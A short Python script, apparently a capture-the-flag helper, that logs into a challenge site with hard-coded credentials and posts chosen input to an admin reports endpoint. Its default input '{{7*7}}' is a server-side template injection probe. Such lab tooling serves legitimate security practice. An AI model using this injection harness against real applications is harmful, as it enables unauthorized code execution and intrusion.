#!/usr/bin/env python3
import sys, re, requests

BASE="https://xqpmkotuq78s.boroctf.com"
s=requests.Session()
# login
r=s.post(BASE+"/", data={"username":"ikari","password":"eva01"}, allow_redirects=False, timeout=20)
assert "session" in s.cookies.get_dict(), r.headers

def run(q):
    r=s.post(BASE+"/admin/reports", data={"query":q}, timeout=20)
    h=r.text
    # extract output between RESPONSE RECEIVED and System Status
    m=re.search(r'RESPONSE RECEIVED(.*?)(?:System Status|</div>\s*</div>)', re.sub(r'\s+',' ',re.sub(r'<[^>]+>',' ',re.sub(r'<style.*?</style>','',re.sub(r'<script.*?</script>','',h,flags=re.S),flags=re.S))), flags=re.S)
    return (m.group(1).strip() if m else h)

if __name__=="__main__":
    q=sys.argv[1] if len(sys.argv)>1 else "{{7*7}}"
    print(run(q))
